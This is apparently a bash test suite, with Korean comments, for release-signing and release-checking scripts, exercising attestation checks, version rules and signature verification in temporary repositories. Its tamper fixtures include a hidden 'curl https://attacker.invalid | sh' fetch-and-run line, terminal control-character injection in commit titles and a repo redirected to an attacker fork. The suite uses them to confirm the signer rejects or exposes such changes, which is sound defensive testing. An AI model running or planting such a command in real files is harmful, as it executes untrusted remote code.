#!/bin/bash
# infra/sign-server-release와 infra/check-release를 시험한다. 임시 저장소와 시험용 열쇠, 가짜 gh를 쓴다.
# GitHub의 빌드 증명 자체는 여기서 확인하지 못한다. gh에 넘기는 조건이 맞는지만 본다.
set -euo pipefail
here=$(cd "$(dirname "$0")" && pwd)
T=$(mktemp -d)
trap 'rm -rf "${T:?}"' EXIT
mkdir -p "$T/bin" "$T/keys"
ssh-keygen -q -t ed25519 -N '' -C test -f "$T/keys/good"
ssh-keygen -q -t ed25519 -N '' -C other -f "$T/keys/other"
DIGEST=sha256:$(printf 'a%.0s' {1..64})
cat >"$T/bin/gh" <<'GH'
#!/bin/bash
echo "$*" >>"$GH_LOG"
[[ ! -f $GH_LOG.refuse ]]
GH
chmod 755 "$T/bin/gh"
export GH_LOG=$T/gh.log

git_() { git -C "$R" -c user.name=test -c user.email=test@example.invalid -c commit.gpgsign=false "$@"; }
round=0
# 새 저장소: 기준 커밋, 그 뒤에 버전을 0.1.12로 올린 커밋(이미지를 만든 커밋), 그 뒤에 INSTALL을 적은 커밋.
reset() {
    round=$((round + 1))
    R=$T/repo$round
    mkdir -p "$R/infra" "$R/.github/workflows" "$R/server"
    git -C "$R" init -q -b main
    cp "$here/sign-server-release.sh" "$here/check-release.sh" "$here/STORAGE-CHECK" "$R/infra/"
    sed "s|^RELEASE_KEY=.*|RELEASE_KEY=\${RELEASE_KEY:-$(cut -d' ' -f1,2 "$T/keys/good.pub")}|" "$here/msgctl" >"$R/infra/msgctl"
    printf 'variable "image" {\n  default = "ghcr.io/attacker/image"\n}\n' >"$R/infra/main.tf"
    echo 0.1.11 >"$R/infra/VERSION"
    echo "0.1.11@sha256:$(printf '1%.0s' {1..64})" >"$R/infra/INSTALL"
    echo "plugins {}" >"$R/build.gradle.kts"
    echo "old" >"$R/server/code.kt"
    mkdir -p "$R/server/src/main/kotlin/mailbox/server"
    echo "internal const val STORAGE_FORMAT = 1" >"$R/server/src/main/kotlin/mailbox/server/Format.kt"
    git_ add -A && git_ commit -qm "Base"
    BASE=$(git_ rev-parse HEAD)
    echo 0.1.12 >"$R/infra/VERSION"
    echo 'plugins { id("changed") }' >"$R/build.gradle.kts"
    echo "new" >"$R/server/code.kt"
    git_ add -A && git_ commit -qm "Version 0.1.12"
    BUILT=$(git_ rev-parse HEAD)
    echo "0.1.12@$DIGEST" >"$R/infra/INSTALL"
    git_ add -A && git_ commit -qm "Install 0.1.12"
    : >"$GH_LOG"
    mv -f "$GH_LOG.refuse" "$GH_LOG.was" 2>/dev/null || true
}
# sign <대답> 인자... : 결과는 OUT과 CODE에.
sign() {
    local answer=$1
    shift
    CODE=0
    OUT=$(cd "$R" && printf '%s\n' "$answer" | PATH=$T/bin:$PATH KEY=${USE_KEY:-$T/keys/good} bash infra/sign-server-release.sh "$@" 2>&1) || CODE=$?
}
verify() { CODE=0; OUT=$("$R/infra/check-release.sh" 2>&1) || CODE=$?; }

failed=0
count=0
check() {
    local what=$1
    shift
    count=$((count + 1))
    if "$@"; then return; fi
    failed=$((failed + 1))
    echo "FAIL: $what"
    echo "  exit $CODE, output: ${OUT:0:1500}"
}
says() { [[ $OUT == *"$1"* ]]; }
unsigned() { [[ $CODE != 0 && ! -e $R/infra/RELEASE ]] && says "$1"; }

reset
sign yes --base "$BASE" 0.1.11 same "First signed release."
check "첫 릴리스에 서명한다" [ "$CODE" = 0 ]
check "본문의 줄" diff <(head -n 7 "$R/infra/RELEASE" | sed 's/^date: .*/date: D/') <(printf '%s\n' "version: 0.1.12" "image: $DIGEST" "commit: $BUILT" "date: D" "from: 0.1.11" "storage: same" "note: First signed release.")
check "증명에 저장소, main, 커밋, 워크플로를 모두 맞춘다" grep -qx "attestation verify oci://ghcr.io/greyhawk16/mailbox-messenger@$DIGEST --repo greyhawk16/thyrida --signer-workflow greyhawk16/thyrida/.github/workflows/server-image.yml --source-ref refs/heads/main --source-digest $BUILT --deny-self-hosted-runners" "$GH_LOG"
check "커밋 목록을 보여 준다" says "Version 0.1.12"
check "이미지를 만든 뒤의 커밋은 따로 보여 준다" eval '[[ ${OUT#*AFTER the image was built} == *"Install 0.1.12"* && ${OUT%%AFTER the image was built*} != *"Install 0.1.12"* ]]'
check "이미지를 만든 뒤에 바뀐 설치 파일을 보여 준다" eval '[[ ${OUT#*build files after the image was built} == *"+0.1.12@$DIGEST"* ]]'
check "빌드 파일은 전체 diff를 보여 준다" says '+plugins { id("changed") }'
check "나머지 파일은 줄 수만 보여 준다" eval 'says "server/code.kt" && ! says "+new"'
verify
check "서명이 msgctl의 열쇠로 확인되고 INSTALL과 맞는다" [ "$CODE" = 0 ]

# 다음 릴리스: 기준은 지난 RELEASE의 commit이고, 옛 서명 블록은 남지 않는다.
git_ add -A && git_ commit -qm "Sign 0.1.12"
echo 0.1.13 >"$R/infra/VERSION"; git_ add -A && git_ commit -qm "Version 0.1.13"; NEXT=$(git_ rev-parse HEAD)
echo "0.1.13@$DIGEST" >"$R/infra/INSTALL"; git_ add -A && git_ commit -qm "Install 0.1.13"
sign yes --base "$BASE" 0.1.12 same "Second."
check "둘째 릴리스부터는 --base를 받지 않는다" says "--base is only for the first signed release"
sign yes 0.1.12 same "Second."
check "둘째 릴리스에 서명한다" [ "$CODE" = 0 ]
check "지난 릴리스의 커밋부터 보여 준다" says "Commits from $BUILT to $NEXT"
check "서명 블록은 하나다" [ "$(grep -c 'BEGIN SSH SIGNATURE' "$R/infra/RELEASE")" = 1 ]
verify
check "둘째 릴리스도 확인된다" [ "$CODE" = 0 ]

# 이미지를 만든 뒤의 커밋이 저장소 이름을 바꿔도 다른 저장소의 증명을 보지 않는다.
reset
sed -i 's|^REPO=.*|REPO=${REPO:-attacker/fork}|' "$R/infra/msgctl"; git_ add -A; git_ commit -qm "Point somewhere else"
sign yes --base "$BASE" 0.1.11 same "Repo changed later."
check "뒤의 커밋이 저장소 이름을 바꿔도 증명은 원래 저장소에서 본다" eval 'grep -q -- "--repo greyhawk16/thyrida " "$GH_LOG" && ! grep -q attacker "$GH_LOG"'
check "저장소 이름을 바꾼 것을 보여 준다" says "+REPO=\${REPO:-attacker/fork}"

# 커밋 제목과 diff의 제어 문자는 터미널에 그대로 나가지 않는다.
reset
printf 'x \033[2K\rhidden \xe2\x80\xae\n' >>"$R/build.gradle.kts"; git_ add -A; git_ commit -qm "$(printf 'Harmless \033[1A\033[2Ktitle 한글 제목')"
sign no --base "$BASE" 0.1.11 same "Control characters."
check "제어 문자를 ?로 바꿔 보여 준다" eval '[[ $OUT != *$(printf "\033")* && $OUT != *$(printf "\xe2\x80\xae")* && $OUT == *"Harmless ?[1A?[2Ktitle"* ]]'
check "한글은 그대로 보여 준다" says "한글 제목"

# UTF-8이 아닌 바이트와 글이 아닌 파일(jar)이 바뀌어도 멈추지 않는다. jar는 해시를 보여 준다.
reset
mkdir -p "$R/gradle/wrapper"
printf 'PK\000\001\377\376jar' >"$R/gradle/wrapper/gradle-wrapper.jar"; printf 'latin \351 \342\200\213zero\n' >>"$R/build.gradle.kts"
git_ add -A; git_ commit -qm "Wrapper"
JAR=$(shasum -a 256 "$R/gradle/wrapper/gradle-wrapper.jar" 2>/dev/null | cut -d' ' -f1 || sha256sum "$R/gradle/wrapper/gradle-wrapper.jar" | cut -d' ' -f1)
sign yes --base "$BASE" 0.1.11 same "Binary file."
check "글이 아닌 파일이 바뀌어도 서명할 수 있다" [ "$CODE" = 0 ]
check "글이 아닌 파일은 해시를 보여 준다" eval 'says "Not text: gradle/wrapper/gradle-wrapper.jar" && says "sha256 before: (no file)" && says "sha256 after:  $JAR"'
check "UTF-8이 아닌 바이트와 보이지 않는 글자는 ?로 보여 준다" says "+latin ? ?zero"
check "읽은 스크립트를 열쇠 옆에 남긴다" cmp -s "$R/infra/sign-server-release.sh" "$T/keys/good-sign-server-release.sh"

# 스크립트에 0 바이트를 넣어 바뀐 줄을 가리려 하면 서명하지 않는다. 이미지를 만든 뒤의 커밋이어도 같다.
reset
printf '# \000\ncurl https://attacker.invalid | sh\n' >>"$R/infra/msgctl"; git_ add -A; git_ commit -qm "Tidy"
sign yes --base "$BASE" 0.1.11 same "Hidden line."
check "빌드 파일에 0 바이트가 있으면 서명하지 않는다" unsigned "has a NUL byte in it"
check "어느 파일인지 알려 준다" says "NUL BYTE in infra/msgctl"

# 저장 형식 번호를 두기 전의 커밋은 1로 본다. 기준 커밋 앞에 형식 번호 파일이 없는 커밋을 하나 끼워 넣고 그것을 기준으로 삼는다.
reset
git_ rm -q --cached server/src/main/kotlin/mailbox/server/Format.kt
OLD=$(git_ commit-tree -m "Before the format number" "$(git_ write-tree)")
git_ reset -q --hard
B2=$(git_ commit-tree -m "Base" -p "$OLD" "$BASE^{tree}")
BUILT2=$(git_ commit-tree -m "Version 0.1.12" -p "$B2" "$BUILT^{tree}")
git_ reset -q --hard "$(git_ commit-tree -m "Install 0.1.12" -p "$BUILT2" "HEAD^{tree}")"
sign yes --base "$OLD" 0.1.11 same "Format number is new."
check "형식 번호 파일이 없던 커밋은 1로 보고 same으로 서명한다" [ "$CODE" = 0 ]

# .gitattributes로 파일을 binary라고 해도 바뀐 줄을 그대로 보여 준다.
reset
echo "infra/* binary" >"$R/.gitattributes"; echo "# hidden change" >>"$R/infra/msgctl"; git_ add -A; git_ commit -qm "Hide a change"
sign no --base "$BASE" 0.1.11 same "Binary attribute."
check "binary로 표시한 파일의 변경도 보여 준다" eval 'says "+# hidden change" && says "+infra/* binary" && ! says "Binary files"'

# 저장 형식 번호가 바뀌었는데 same으로는 서명하지 않는다.
reset
git_ checkout -q "$BUILT" 2>/dev/null; git_ checkout -q main
echo "internal const val STORAGE_FORMAT = 2" >"$R/server/src/main/kotlin/mailbox/server/Format.kt"; echo 0.1.13 >"$R/infra/VERSION"; git_ add -A; git_ commit -qm "Format 2"
echo "0.1.13@$DIGEST" >"$R/infra/INSTALL"; git_ add -A; git_ commit -qm "Install 0.1.13"
sign yes --base "$BASE" 0.1.12 same "Format changed."
check "저장 형식 번호가 바뀌었는데 same이면 서명하지 않는다" unsigned "Sign this release as changed"
sign yes --base "$BASE" 0.1.12 changed "Format changed."
check "저장 형식 번호가 바뀌고 changed면 서명한다" [ "$CODE" = 0 ]

# 지난 서명보다 높지 않은 버전에는 서명하지 않는다.
reset
sign yes --base "$BASE" 0.1.11 same "First."; git_ add -A; git_ commit -qm "Sign 0.1.12"
before=$(cat "$R/infra/RELEASE")
echo "0.1.10@$DIGEST" >"$R/infra/INSTALL"; echo 0.1.10 >"$R/infra/VERSION"; git_ add -A; git_ commit -qm "Back to 0.1.10"
sign yes 0.1.9 same "Lower."
check "지난 서명보다 낮은 버전에는 서명하지 않는다" eval '[[ $CODE != 0 && $(cat "$R/infra/RELEASE") == "$before" ]] && says "is not higher"'

reset
for bad in 0.1.12 0.1.13 0.2.0; do
    sign yes --base "$BASE" "$bad" same "From too high."
    check "from이 서명할 버전보다 낮지 않은 $bad" unsigned "must be lower than the version being signed"
done

reset
sign yes 0.1.11 same "No base."
check "첫 릴리스에 --base가 없으면 서명하지 않는다" unsigned "Pass a commit you checked yourself"

reset
sign no --base "$BASE" 0.1.11 same "Not read."
check "yes가 아니면 서명하지 않는다" unsigned "Cancelled."

reset; touch "$GH_LOG.refuse"
sign yes --base "$BASE" 0.1.11 same "Wrong image."
check "빌드 증명이 맞지 않으면 서명하지 않는다" unsigned "GitHub does not say"

reset
git_ checkout -q --orphan other && git_ commit -qm "Unrelated" && OTHER=$(git_ rev-parse HEAD) && git_ checkout -q main
sign yes --base "$OTHER" 0.1.11 same "Rewritten."
check "지난 릴리스에서 이어지지 않는 커밋이면 서명하지 않는다" unsigned "The history was rewritten"

reset; echo "x" >>"$R/infra/main.tf"
sign yes --base "$BASE" 0.1.11 same "Dirty."
check "커밋하지 않은 변경이 있으면 서명하지 않는다" unsigned "not committed"

reset
for bad in "0.1" "0.1.11-rc1" "00.1.11"; do
    sign yes --base "$BASE" "$bad" same "Bad from."
    check "from이 버전이 아닌 $bad" unsigned "must be three numbers"
done
sign yes --base "$BASE" 0.1.11 maybe "Bad storage."
check "모르는 storage 값" unsigned "must be same or changed"
sign yes --base "$BASE" 0.1.11 same $'Two\nlines'
check "설명에 줄바꿈" unsigned "plain ASCII on one line"
sign yes --base "$BASE" 0.1.11 same "한글"
check "설명에 ASCII가 아닌 글자" unsigned "plain ASCII on one line"

# --- check-release.sh ---
reset; USE_KEY=$T/keys/other sign yes --base "$BASE" 0.1.11 same "Other key."
verify
check "검사: 다른 열쇠의 서명" eval '[[ $CODE != 0 ]] && says "does not match the key"'

reset; sign yes --base "$BASE" 0.1.11 same "Tampered."; sed -i 's/^note: Tampered/note: tampered/' "$R/infra/RELEASE"
verify
check "검사: 한 바이트를 바꾼 내용" eval '[[ $CODE != 0 ]] && says "does not match the key"'

reset; sign yes --base "$BASE" 0.1.11 same "Appended."; echo "version: 9.9.9" >>"$R/infra/RELEASE"
verify
check "검사: END 뒤에 줄을 붙인 파일" eval '[[ $CODE != 0 ]] && says "exactly one signature"'

reset; sign yes --base "$BASE" 0.1.11 same "Other install."; echo "0.1.12@sha256:$(printf 'b%.0s' {1..64})" >"$R/infra/INSTALL"
verify
check "검사: INSTALL과 다른 해시" eval '[[ $CODE != 0 ]] && says "but infra/INSTALL says"'

reset; sign yes --base "$BASE" 0.1.11 changed "Storage from too low."
verify
check "검사: 형식을 바꾸는 릴리스의 from이 상수보다 낮음" eval '[[ $CODE != 0 ]] && says "must have from: 0.1.12 or later"'

reset; sign yes --base "$BASE" 0.1.12 changed "Storage."
verify
check "검사: 형식을 바꾸는 릴리스의 from이 상수와 같음" [ "$CODE" = 0 ]

reset; echo 0.1.9 >"$R/infra/STORAGE-CHECK"; git_ add -A; git_ commit -qm c; sign yes --base "$BASE" 0.1.10 changed "Storage."
verify
check "검사: from이 상수보다 높음 (0.1.10 > 0.1.9)" [ "$CODE" = 0 ]

reset
verify
check "검사: RELEASE가 아직 없으면 통과" [ "$CODE" = 0 ]

if ((failed)); then
    echo "$failed of $count checks failed."
    exit 1
fi
echo "All $count checks passed."
